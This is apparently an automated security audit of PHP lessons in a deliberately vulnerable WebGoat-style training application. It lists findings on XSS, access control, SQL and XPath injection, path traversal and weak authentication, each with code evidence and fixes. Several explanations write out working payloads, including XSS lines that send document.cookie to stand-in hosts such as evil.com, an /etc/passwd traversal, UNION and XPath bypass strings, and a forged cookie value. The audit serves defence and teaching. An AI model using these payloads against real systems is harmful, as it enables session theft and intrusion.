
## challenges/single/AccessControlMatrix/index.php

### [MEDIUM] Reflected XSS via unescaped user input in HTML output
- **File**: `challenges/single/AccessControlMatrix/index.php:73-74`
- **CWE**: CWE-79
- **Evidence**:
```php
$string = "<h4>User $_POST[user] [".
    $userRoleTitle."] requested Resource $resource : ";
```
- **Explanation**: `$_POST['user']` (and the derived `$resource` from `$_POST['resource']`) are interpolated directly into an HTML string that is appended to `$this->htmlContent` (line 87) and rendered to the page, without any HTML encoding (e.g. `htmlspecialchars`). An attacker who can induce a victim to submit a crafted POST request (or via any UI that forwards these parameters) can inject arbitrary JavaScript, e.g. `user=<script>document.location='//evil/?c='+document.cookie</script>`, resulting in session theft or defacement. The value is reflected on every request, making it a classic reflected XSS. Note that `getUserId()` correctly uses a parameterized query, so SQL injection is not present here — only the output-encoding flaw.

_No other vulnerabilities found._ (The SQL statements in `getUserId()` and `reset()` use constants or bound parameters and are not injectable; the access-control behavior is the intentional subject of the lesson.)

## challenges/single/BusinessLayerAccessControl/index.php

### [HIGH] Missing authorization check on Delete action (broken access control)
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:91-105`
- **CWE**: CWE-862
- **Evidence**:
```
} elseif ($_POST['action'] == "Delete") {
    $loggedUser = $this->getSessionData(self::SESSION_NAME);

    if ($_POST['user'] == $loggedUser) {
        //User trying to delete himself. Error!!
        $this->addErrorMessage("Cannot delete itself");
    } else {

        $loggedInUserRole = $this->getRole($loggedUser);
        if ($loggedInUserRole == "employee") {
            $this->setCompleted(true);
        }

        $this->deleteUser($_POST['user']);
    }
}
```
- **Explanation**: The `Delete` branch never verifies that the logged-in user has the `admin` role before performing the deletion. The role is fetched but only used to mark the lesson complete — `deleteUser()` is executed regardless. Any authenticated low-privileged user (e.g. an `employee`) can send a crafted POST request with `action=Delete` and an arbitrary `user` id to delete any account in the system, including admins and managers. The authorization decision is also made solely on the client side: the "Delete" button is only rendered for admins (line 191-197), but the server never enforces it, so tampering with the request bypasses the business-layer control entirely.

### [HIGH] IDOR: unauthorized disclosure of sensitive user data via View action
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:87-89` (and `202-244`)
- **CWE**: CWE-639
- **Evidence**:
```
} elseif ($_POST['action'] == "View") {
    $this->showScreen3();
    return true;
```
```
private function showScreen3()
{
    $userDetails = $this->getUsers($_POST['user']);
    ...
    <th>Salary</th>
    <td>$userDetails[salary]</td>
    ...
    <th>Credit Card</th>
    <td>$userDetails[cc_no]</td>
```
- **Explanation**: `showScreen3()` renders the record for whatever `user` id is supplied in the POST body, with no check that the id belongs to the logged-in user or that the logged-in user's role permits viewing it. An `employee` (who is only ever shown their own record in the UI, lines 168-170) can tamper the `user` POST parameter to view any other user's salary and full credit card number (`cc_no`). The access decision is delegated entirely to which buttons the UI renders, which is a classic business-layer access control flaw.

### [MEDIUM] Plaintext password storage and comparison
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:265` (and `301`, `305-322`)
- **CWE**: CWE-256
- **Evidence**:
```
$userResult = \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE id = ? and password = ?", $user, $pass);
return (count($userResult) > 0 ? 1: 0);
```
```
role varchar(30) not null, first_name varchar(50), last_name varchar(50), password varchar(50),
```
- **Explanation**: Passwords are stored in the database in cleartext (the `reset()` seed data inserts literal passwords such as `'larry'`, `'moe'`, `'john'`) and authentication is performed by direct plaintext equality in the SQL query. Anyone with read access to the database (e.g. via SQL injection elsewhere in the application, backups, or logs) obtains every user's reusable credential. Passwords should be stored as salted adaptive hashes (e.g. `password_hash()`).

### [MEDIUM] Missing CSRF protection on state-changing actions
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:74-107`
- **CWE**: CWE-352
- **Evidence**:
```
if (isset($_POST['user']) && isset($_POST['password'])) {
    ...
} elseif (isset($_POST['action'])) {    //Form of screen 2
    if ($_POST['action'] == "Logout") {
        $this->logout();
    } elseif ($_POST['action'] == "View") {
    ...
    } elseif ($_POST['action'] == "Delete") {
```
- **Explanation**: The forms rendered in `showScreen1()` and `showScreen2()` contain no CSRF token, and the POST handlers perform state-changing operations (login as another user, delete a user account) based solely on attacker-controllable request parameters combined with the ambient session cookie. An attacker can craft an auto-submitting cross-site form that deletes arbitrary user accounts (`action=Delete`, `user=<id>`) or logs the victim in as a different account (`user=<id>`, `password=<known password>`) while the victim's session cookie is attached.

### [LOW] Hardcoded credentials in source code
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:305-322`
- **CWE**: CWE-798
- **Evidence**:
```
('employee', 'Larry', 'Stooge', 'larry', '9175 Guilford Rd',
...
('admin', 'John', 'Wayne', 'john', '129 Third St',
```
- **Explanation**: Valid username/password pairs for every role, including the `admin` account, are hardcoded in the source. Anyone with access to the source code (public repository, deployed files) can authenticate as the administrator without any attack against the authentication mechanism itself.

## challenges/single/FailOpenAuthentication/index.php

### [HIGH] Fail-open authentication on exception
- **File**: `challenges/single/FailOpenAuthentication/index.php:87-91`
- **CWE**: CWE-288 (Authentication Bypass Using an Alternate Path)
- **Evidence**:
```php
try {
    if ($_POST['username'] == self::USERNAME && $_POST['password'] == self::PASSWORD) {
        // Login successful using valid credentials
        // Do nothing
    } else {
        // Login not successful. Delete the session, show the message
        $this->deleteSessionData(self::SESSION_NAME);
        $this->addErrorMessage("Invalid username or password");
    }
} catch (\Exception $e) {
    // Because of the exception session
    // is not deleted and Login in successful
    $this->setCompleted(true);
}
```
- **Explanation**: The session data (`login` = attacker-supplied username) is written *before* the credential check (line 76). If the credential comparison throws an exception (e.g., by omitting the `password` parameter entirely, causing an undefined-index error, or by supplying arrays instead of strings via `username[]=`/`password[]=` which breaks the string comparison), the `catch` block runs and the flow continues as a successful login. Since line 99 only checks whether session data `login` exists, an attacker who never supplies `password` (or supplies malformed values) is authenticated as any username without knowing the password. The correct pattern is to delete the session in the exception handler (or validate input before storing session state), i.e., "fail closed".

### [MEDIUM] Reflected/stored XSS via unescaped username in welcome message
- **File**: `challenges/single/FailOpenAuthentication/index.php:121`
- **CWE**: CWE-79 (Cross-site Scripting)
- **Evidence**:
```php
$this->htmlContent .= "<h4>Welcome $username.</h4><br>
```
- **Explanation**: `$username` originates from `$_POST['username']` (line 76), is persisted in the session, and is interpolated into HTML output without `htmlspecialchars()` or any escaping. An attacker submits `username=<script>document.location='//evil/?c='+document.cookie</script>` (which also passes the fail-open path above, or any value that survives a failed login attempt since the session is saved before validation). The payload is then rendered in the victim's browser on the logged-in page, allowing session/cookie theft or page defacement in the hosting application's origin.

### [LOW] Hardcoded credentials
- **File**: `challenges/single/FailOpenAuthentication/index.php:31-32`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```php
const USERNAME = "webgoat";
const PASSWORD = "webgoat";
```
- **Explanation**: Valid credentials are embedded in source code in plaintext. Anyone with access to the source (public repository, code review, decompiled deployment) can log in as the legitimate user. Credentials should be stored outside the codebase (e.g., environment configuration) and hashed rather than compared as plaintext constants.

## challenges/single/ForcedBrowsing/index.php

_No vulnerabilities found._

This file is a deliberately vulnerable training lesson (WebGoat-style challenge). The "forced browsing" behavior (lines 64–67) is the intended lesson mechanic: reaching a URL ending in `/conf` merely marks the lesson complete and prints static HTML — there is no real password reset, no sensitive data exposure, no authentication bypass affecting the application itself. No injection, XSS, access control, or configuration flaw exploitable outside the simulated lesson is present in this code.

## challenges/single/ForgotPassword/index.php

### [HIGH] Reflected XSS via unescaped `$_POST['username']` echoed into HTML
- **File**: `challenges/single/ForgotPassword/index.php:81`
- **CWE**: CWE-79
- **Evidence**:
```php
$message = "<br><h4>Dear $_POST[username], your password is ".self::PASSWORD." </h4>";
$this->htmlContent .= $message;
```
- **Explanation**: The `username` value from the POST body is interpolated directly into the HTML response without any escaping (`htmlspecialchars`, etc.). An attacker can craft a cross-site form (auto-submitting via CSRF) that POSTs `username=<img src=x onerror=alert(document.cookie)>` along with `color=green`; when the victim views the response, the injected script executes in the context of the application origin, allowing cookie/session theft or actions performed as the victim. Note the XSS fires on the *success* branch, which is trivially reachable since the required values (`admin`/`green`) are guessable/hardcoded.

### [MEDIUM] Hardcoded credentials in source code
- **File**: `challenges/single/ForgotPassword/index.php:32-34`
- **CWE**: CWE-798
- **Evidence**:
```php
const USERNAME = "admin";
const FAV_COLOR = "green";
const PASSWORD = "!sj@LHU88&2G";
```
- **Explanation**: The admin username and plaintext password are embedded as constants in the source. Anyone with access to the repository, source deployment artifacts, or this file via a source-disclosure bug obtains valid admin credentials. Additionally, because the secret "security question" answer (`green`) is a low-entropy value from a tiny keyspace, the password-recovery flow it protects is trivially guessable — an attacker can retrieve the admin password with a handful of requests.

### [MEDIUM] Password-recovery flow discloses the actual password with no authentication or rate limiting
- **File**: `challenges/single/ForgotPassword/index.php:71-82`
- **CWE**: CWE-307 (and CWE-640)
- **Evidence**:
```php
if (isset($_POST['submit'])) {

    if ($_POST['username'] == self::USERNAME && $_POST['color'] == self::FAV_COLOR) {
        // If the submission is correct
        $this->setCompleted(true);
        ...
        $message = "<br><h4>Dear $_POST[username], your password is ".self::PASSWORD." </h4>";
```
- **Explanation**: The "forgot password" mechanism reveals the real password in plaintext to anyone who supplies a guessable username plus a one-of-a-few static answer, with no CAPTCHA, lockout, or rate limiting. An attacker can brute-force the color answer (only a handful of common colors) in an automated loop and recover the admin password, gaining full account takeover. A secure design would return a reset token via a verified out-of-band channel, never the current password.

## challenges/single/HTTPOnly/index.php

### [LOW] Session cookie set without the HttpOnly flag
- **File**: `challenges/single/HTTPOnly/index.php:60`
- **CWE**: CWE-1004
- **Evidence**:
```
setcookie("unique2u", "SESSION-123456678", null, null, null, null, false);
```
- **Explanation**: The `unique2u` cookie is emitted with the `$httponly` parameter explicitly set to `false`, making it readable by client-side JavaScript. If any XSS exists elsewhere in the application (this lesson is categorized under "Cross-Site Scripting (XSS)", so such injection is in scope), an attacker's script can exfiltrate the cookie via e.g. `document.cookie` sent to an attacker-controlled endpoint, enabling session hijacking. The same pattern is repeated at line 76 when toggling the flag on, so the default state of the lesson leaves the cookie exposed. Note: this appears to be the intentional teaching point of the lesson and the cookie value is a static placeholder (`SESSION-123456678`) rather than a real session token, which limits the practical impact in this specific file — hence LOW. In a production context, cookies carrying session identifiers must always be set with `HttpOnly` (and `Secure`), e.g. `setcookie("unique2u", $value, ['httponly' => true, 'secure' => true, 'samesite' => 'Lax'])`.

## challenges/single/HiddenFields/index.php

### [HIGH] Price taken from client-controlled hidden field (parameter tampering)
- **File**: `challenges/single/HiddenFields/index.php:65`
- **CWE**: CWE-602
- **Evidence**:
```
            $amountCharged = $_POST['quantity'] * $_POST['price'];
            $this->htmlContent .= "<h4>The total amount charged from your Credit Card: $amountCharged</h4>";

            if ($_POST['price'] < 3000) {
                $this->setCompleted(true);
            }
```
- **Explanation**: The unit price (`$_POST['price']`) is supplied by the client (via a hidden form field) and trusted by the server to compute the amount charged to the credit card and to decide whether the transaction succeeds. An attacker can intercept the request (e.g., with a proxy) and set `price` to any value — including `0` or a negative number — to purchase items for an arbitrary amount, bypassing the server-side pricing entirely. The server must look up the authoritative price from its own data store instead of accepting it from the client. (Note: this appears to be an intentionally vulnerable training lesson; in a production application this would be a serious business-logic flaw.)

## challenges/single/LogSpoofing/index.php

### [HIGH] Reflected XSS via unescaped user input
- **File**: `challenges/single/LogSpoofing/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```php
$userName = urldecode($_POST['username']);

if (strpos($userName, "\n") !== false) {   // If the submission is correct
    $this->setCompleted(true);
    $userName = str_replace("\n", "<br>", $userName);   //To display a new line in HTML
}
$this->htmlContent .= " $userName";
```
- **Explanation**: The user-supplied `username` POST parameter is reflected directly into the HTML page without any output encoding (`htmlspecialchars`) or input sanitization. An attacker can submit `username=<script>document.location='//evil.com/?c='+document.cookie</script>` (or an `<img src=x onerror=...>` payload) and the script executes in the browser of any user who views the resulting page, enabling session hijacking, defacement, or phishing. The `str_replace("\n", "<br>")` on line 71 confirms that raw HTML from user input is intentionally rendered, so tag injection is not blocked by any filter. Note that the echo occurs on every form submission, not only for the "correct" answer, so the injection works unconditionally. The intended lesson (log injection via `%0d%0a`) is simulated, but the implementation turns the log-viewing simulation into a live XSS sink.

## challenges/single/NumericSQLInjection/index.php

### [HIGH] SQL Injection via unparameterized concatenation of user input
- **File**: `challenges/single/NumericSQLInjection/index.php:147`
- **CWE**: CWE-89
- **Evidence**:
```php
return \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE station = ".$id); //Notice the concatenation
```
- **Explanation**: `getWeatherInfo()` is called at line 106 with `$_POST['station']` without any validation, casting, or parameterization. The value is concatenated directly into the SQL statement, so an attacker who submits `station = 101 OR 1=1` (or any arbitrary SQL, e.g. `101 UNION SELECT ...`) controls the query. This allows full injection into the SELECT statement — reading arbitrary rows, and depending on the underlying `jf::SQL` implementation/driver, stacked queries may also be possible, leading to data exfiltration or modification of the application database. Even though the vulnerable call is wrapped in a lesson that *teaches* this injection, the code path is reachable by any unauthenticated user of the application and the injected query executes for real.

### [MEDIUM] Reflected XSS via unescaped echo of `$_POST['station']`
- **File**: `challenges/single/NumericSQLInjection/index.php:89`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "<div class='alert alert-warning'>
    SELECT * FROM weather_info WHERE station = $_POST[station]</div></div></div>";
```
- **Explanation**: The raw `$_POST['station']` value is interpolated directly into the HTML output without `htmlspecialchars()` or any output encoding. An attacker can craft a POST request (or a link/auto-submitting form that triggers it) with `station` containing e.g. `<script>document.location='//evil/?c='+document.cookie</script>`, which is then rendered in the victim's browser in the application's origin. This enables reflected XSS — session/cookie theft, defacement of the lesson page, or driving authenticated users' browsers to perform actions on the application.

### [MEDIUM] Second-order reflected XSS via injected query results rendered unescaped
- **File**: `challenges/single/NumericSQLInjection/index.php:109-116`
- **CWE**: CWE-79
- **Evidence**:
```php
foreach ($queryResults as $result) {
    $this->htmlContent .= "
    <tr>
        <td>$result[station]</td>
        <td>$result[name]</td>
        <td>$result[state]</td>
        <td>$result[min_temp]</td>
        <td>$result[max_temp]</td>
    </tr>";
}
```
- **Explanation**: Database values returned by the injectable query (line 147) are echoed into HTML without encoding. Because the same request's SQL injection allows `UNION SELECT` of arbitrary strings into the `name`/`state` columns, an attacker can inject markup such as `101 UNION SELECT 1,'<img src=x onerror=alert(1)>','x',1,1` and have it executed as HTML/JavaScript in the rendered table. This turns the SQL injection into a persistent-in-request XSS vector with the same session-theft impact as above.

## challenges/single/PathBasedAccessControl/index.php

### [HIGH] Path Traversal — Arbitrary File Read via unsanitized `$_POST['file']`
- **File**: `challenges/single/PathBasedAccessControl/index.php:86-92`
- **CWE**: CWE-22
- **Evidence**:
```php
$fileName = $_POST['file'];
$filePath = $allowedDir.$fileName;

if (file_exists($filePath)) {
    // Add pre tags so that file is displayed in actual format
    $this->htmlContent .= "$fileName<pre>";
    $this->htmlContent .= file_get_contents($filePath);
```
- **Explanation**: The user-supplied `file` parameter is concatenated directly onto the allowed directory path with no validation, canonicalization, or `realpath()`/`basename()` check. An attacker can bypass the intended directory restriction by POSTing e.g. `file=../../../../etc/passwd` (or `..%2f..%2f...` variants), causing `file_get_contents()` to read and display arbitrary files readable by the web server user — including application configuration files containing credentials (e.g., the framework's DB config or session data). The check at line 95 (`strpos($fileName, "/") != false`) is not a security control; it only marks the lesson "completed" and is trivially satisfied by the same traversal payload. Impact: disclosure of sensitive files on the host (source code, credentials, `/etc/passwd`, etc.).

### [MEDIUM] Reflected XSS via unsanitized `$_POST['file']` echoed into HTML
- **File**: `challenges/single/PathBasedAccessControl/index.php:91`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "$fileName<pre>";
```
- **Explanation**: The raw, user-controlled `$_POST['file']` value is interpolated into the HTML response without `htmlspecialchars()` or any output encoding. An attacker can craft a request with `file=<script>document.location='https://evil.example/?c='+document.cookie</script>` (or an event-handler payload such as `<img src=x onerror=...>`); when the response is rendered, the script executes in the victim's browser in the application's origin. Since the value is reflected from a POST parameter, an attacker can deliver it via a cross-site auto-submitting form or an induced POST, enabling session hijacking/cookie theft (if cookies lack HttpOnly), defacement of the lesson page, or keylogging. Note that even a non-existent filename reaches this sink only when `file_exists()` passes, so the payload should be combined with a traversal path to a file that exists (e.g. `../../etc/passwd<img src=x onerror=alert(1)>`), which is trivially achievable given the path traversal above.

## challenges/single/SessionFixation/index.php

### [HIGH] Stored XSS via unescaped email content
- **File**: `challenges/single/SessionFixation/index.php:148` (stored at line 79)
- **CWE**: CWE-79
- **Evidence**:
```php
$this->saveSessionData(self::SESSION_STAGE1, $_POST['content']); //Save the email contents
```
```php
private function showStage2($emailContent)
{
    $this->htmlContent .= file_get_contents(__DIR__."/stage2.html");
    $this->htmlContent .= $emailContent;
}
```
- **Explanation**: The raw value of `$_POST['content']` is stored in the session without any validation beyond containing the substring `?SID=`, and is later concatenated directly into the HTML page (`$this->htmlContent .= $emailContent;`) with no HTML encoding. An attacker can craft a page/form that submits `content` containing e.g. `<script>...</script>?SID=x` (or an `<img onerror>` payload) to this endpoint; when the victim views stage 2, the payload executes in the context of the application origin, allowing cookie theft, session hijacking, or actions on behalf of the victim. The value must be escaped with `htmlspecialchars()` before being echoed.

### [LOW] Hardcoded credentials
- **File**: `challenges/single/SessionFixation/index.php:34-35`
- **CWE**: CWE-798
- **Evidence**:
```php
const USERNAME = "Jane";
const PASSWORD = "tarzan";
```
- **Explanation**: Valid login credentials are hardcoded in source (and even disclosed in the hints at line 67: `'Stage 3: Log in as Jane with user name jane and password tarzan'`). Anyone with access to the source or the rendered hints page can authenticate as this user. Credentials should not be embedded in code or revealed in UI hints; if this is an intentional lesson fixture, it should still be moved to configuration outside the codebase.

## challenges/single/WeakAuthenticationCookie/index.php

### [HIGH] Forgeable authentication cookie using trivially reversible encoding
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:131-138`
- **CWE**: CWE-344 (Use of Insufficiently Random Values)
- **Evidence**:
```php
private function encode($string)
{
    for ($i = 0; $i < strlen($string); $i++) {
        $string[$i] = chr(ord($string[$i]) + 1);
    }

    return strrev($string);
}
```
```php
if ($_COOKIE[self::AUTH_COOKIE] == $this->encode(self::USERNAME1.self::SALT)) {
    $this->showWelcomeMessage(self::USERNAME1);
} elseif ($_COOKIE[self::AUTH_COOKIE] == $this->encode(self::USERNAME2.self::SALT)) {
```
- **Explanation**: The "authentication cookie" is not a random session token or a keyed MAC — it is merely the username concatenated with a hardcoded salt, with each character incremented by one and the string reversed. An attacker who knows the scheme (and the salt is hardcoded in source) can compute `AuthCookie` for any username without authenticating. For example, for `alice` + salt `12345` the cookie is `fcbnj23456` (each char +1, reversed). Setting this cookie grants full authentication as `alice` (and marks the lesson complete), completely bypassing the login form. Any authentication decision based on a client-controlled, predictably derived value is a broken-authentication flaw.

### [HIGH] Reflected XSS via unescaped username in welcome message
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:119`
- **CWE**: CWE-79 (Cross-site Scripting)
- **Evidence**:
```php
$this->showWelcomeMessage($_POST['username']);
```
```php
$this->htmlContent .= "<h4>Welcome $name! You have been logged in.</h4><br>
```
- **Explanation**: `$_POST['username']` is passed directly into `showWelcomeMessage()` and interpolated into the HTML response without any escaping (`htmlspecialchars`, etc.). An attacker can submit `username` = `<script>document.location='https://evil.example/?c='+document.cookie</script>` with a matching `password` value (the login check only requires `username == password`, e.g. posting the payload in both fields), causing script execution in the victim's browser via a crafted auto-submitting form or CSRF'd POST. Impact: session/cookie theft and actions performed in the victim's context on this host.

### [MEDIUM] Hardcoded credentials and hardcoded cryptographic salt
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:32-35`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```php
const USERNAME1 = "webgoat";
const USERNAME2 = "owasp";
const USERNAME3 = "alice";
const SALT = "12345";
```
- **Explanation**: Valid usernames, the password values (each account's password equals its username, checked at lines 71 and 74), and the salt used to derive the auth cookie are all hardcoded in source. Anyone with access to the source (or the repository) obtains valid credentials for all accounts and the secret material needed to forge cookies for every user, including `alice`, whose cookie cannot be obtained through the login form at all. Secrets embedded in code cannot be rotated per deployment and leak through version control and source disclosure.

## challenges/single/XPATHInjection/index.php

### [HIGH] XPath Injection in login query
- **File**: `challenges/single/XPATHInjection/index.php:70`
- **CWE**: CWE-643
- **Evidence**:
```php
$employees = $xml->xpath("/employees/employee[loginID='$_POST[username]' and passwd='$_POST[pass]']");
```
- **Explanation**: User-controlled `$_POST['username']` and `$_POST['pass']` are interpolated directly into the XPath expression without any sanitization, escaping, or use of parameterized queries. An attacker can submit a username such as `' or '1'='1` (or `'*` / `' or 1=1 or '`) to break out of the string literal and inject arbitrary XPath boolean logic. This bypasses the authentication check entirely — e.g., the payload `username=' or 'a'='a` matches every `<employee>` node, returning all records and satisfying the `count($employees) > 1` success condition. Beyond authentication bypass, the attacker can enumerate the entire `employees.xml` dataset (login IDs, account numbers, salaries) since all matched nodes are echoed into the page at lines 81–88. The correct fix is to use `xpath()` with bound parameters (e.g., via `XSLT`/`XPathEvaluator` with variables, or at minimum escape quotes in the input) and never use injected data to make authorization decisions.

## challenges/single/XSS1/index.php

### [HIGH] Reflected XSS via unescaped `$_POST['pin']` echoed into HTML
- **File**: `challenges/single/XSS1/index.php:71-72`
- **CWE**: CWE-79
- **Evidence**:
```php
$pin = $_POST['pin'];

if (!is_numeric($pin) || (strlen($pin) != 3)) {
    $message = "Sorry, the pin '$pin' is Invalid";
    $this->htmlContent .= "<div class='text-center alert alert-danger'>$message</div>";
```
- **Explanation**: The user-supplied `$_POST['pin']` value is interpolated directly into an HTML string without `htmlspecialchars()`/`htmlentities()` (or any output encoding). An attacker who can induce a victim to submit a crafted POST request (e.g., via a cross-site auto-submitting form, since there is no CSRF token) can inject arbitrary markup such as `<script>document.location='//evil.example/?c='+document.cookie</script>`. The injected script executes in the application's origin, enabling cookie/session theft, DOM manipulation, and credential harvesting. Note that `is_numeric()` does not sanitize — a payload like `<script>alert(1)</script>` fails the numeric check and is echoed verbatim into the alert div.

### [MEDIUM] Client-controlled lesson completion (broken access control on state update)
- **File**: `challenges/single/XSS1/index.php:79-81`
- **CWE**: CWE-807
- **Evidence**:
```php
// If the submission is correct
if (isset($_POST['success'])) {
    $this->setCompleted(true);
}
```
- **Explanation**: Lesson completion is granted based solely on an attacker-controlled POST parameter (`success`) with no server-side verification that the lesson's objective was actually achieved. Any user can mark any lesson as completed by sending `POST ... success=1`, defeating the integrity of the training/assessment platform's progress tracking and grading.

## challenges/single/XSS2/index.php

### [HIGH] Stored XSS via unescaped message output
- **File**: `challenges/single/XSS2/index.php:78`
- **CWE**: CWE-79
- **Evidence**:
```
foreach ($allMessages as $message) {
    $this->htmlContent .= "<li>$message[message]</li>";
}
```
- **Explanation**: User-supplied input from `$_POST['message']` (line 65) is stored in the database via `addMessage()` without any sanitization, and is later rendered directly into the HTML page at line 78 without `htmlspecialchars()` or equivalent escaping. An attacker can submit a message such as `<script>document.location='http://evil.example/?c='+document.cookie</script>`, which is persisted (stored XSS) and then executed in the browser of every user who views the lesson page. Because the payload is stored server-side, it fires for all visitors until messages are deleted, enabling session hijacking, credential theft, or defacement of the page for other users.

## challenges/single/XSS3/index.php

### [HIGH] Cross-Site Scripting (XSS) via unsanitized POST input
- **File**: `challenges/single/XSS3/index.php:62`
- **CWE**: CWE-79
- **Evidence**:
```php
if (isset($_POST['submit'])) {
    $this->addMessage($_POST['message']);
}
```
- **Explanation**: The user-controlled `$_POST['message']` value is passed directly to `addMessage()` without any sanitization or output encoding. The lesson's own hints confirm the injected content ends up rendered in the page DOM ("`&lt;script&gt;` will not work as the page is already loaded" / "Look at the number after # in the URL"), i.e. attacker-supplied data flows into the rendered HTML/DOM. An attacker can craft a URL or auto-submitting form containing a payload such as `<img src=x onerror=alert(document.cookie)>` (or a DOM-fragment payload like `#<script>...</script>` consumed by the lesson's client-side JavaScript) that executes JavaScript in the browser of any user who visits it. Since this is a training platform where users are logged in, successful exploitation allows session/cookie theft, actions performed in the victim's session (e.g., forging the `success` POST to mark lessons complete), and defacement of the lesson page. The input should be escaped with `htmlspecialchars($msg, ENT_QUOTES, 'UTF-8')` before being rendered, and any client-side DOM insertion should use safe APIs (`textContent`) rather than `innerHTML`.
